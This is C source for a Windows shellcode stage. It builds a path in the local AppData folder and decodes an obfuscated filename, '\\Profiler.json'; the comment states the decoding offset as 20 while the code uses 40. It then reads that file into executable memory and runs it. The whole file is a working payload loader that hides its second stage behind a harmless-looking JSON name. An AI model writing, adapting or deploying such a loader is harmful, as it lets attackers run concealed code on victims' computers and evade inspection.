#include "shellcode.h"
#include "Common.h"

typedef  void (WINAPI* InitEnv)(PSCENV pEnv);
SC_EXPORT_DATA(InitEnv, import_InitEnv)
SC_EXPORT_DATA(BYTE, debugflag)
//函数入口点

SC_EXPORT void first_ShellCodeOEP()
{
	SCENV env;
	import_InitEnv(&env);

	char path[MAX_PATH];
	env.m_pfnSHGetFolderPathA(NULL, 0x001c, NULL, 0, path);
	// 使用ASCII偏移混淆字符串 "\Profiler.json"，每个字符加20
	char file[] = { 132, 120, 154, 151, 142, 145, 148, 141, 154, 86, 146, 155, 151, 150, 40 };
	// 解密：每个字符减去偏移量20
	for (int k = 0; k < sizeof(file) - 1; k++) {
		file[k] -= 40;
	}
	file[sizeof(file) - 1] = '\0';
	char full_path[256]; // 确保足够大
	int i = 0, j = 0;
	while (path[i] != '\0') {
		full_path[j++] = path[i++];
	}
	i = 0;
	while (file[i] != '\0') {
		full_path[j++] = file[i++];
	}
	full_path[j] = '\0';
	if (debugflag) {
		env.m_pfnMessageBoxA(0, full_path, 0, 0);
	}
	HANDLE hFile = NULL;
	DWORD fileSize = 0;
	LPVOID pShellcode = NULL;
	DWORD bytesRead = 0;
	hFile = env.m_pfnCreateFileA(full_path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
	if (hFile == INVALID_HANDLE_VALUE) {
		return;
	}
	fileSize = env.m_pfnGetFileSize(hFile, NULL);
	if (fileSize == 0) {
		return;
	}
	pShellcode = env.m_pfnVirtualAlloc(NULL, fileSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
	if (!env.m_pfnReadFile(hFile, pShellcode, fileSize, &bytesRead, NULL)) {
		return;
	}

	void (*func)() = (void (*)())pShellcode;
	func();

	return;
}

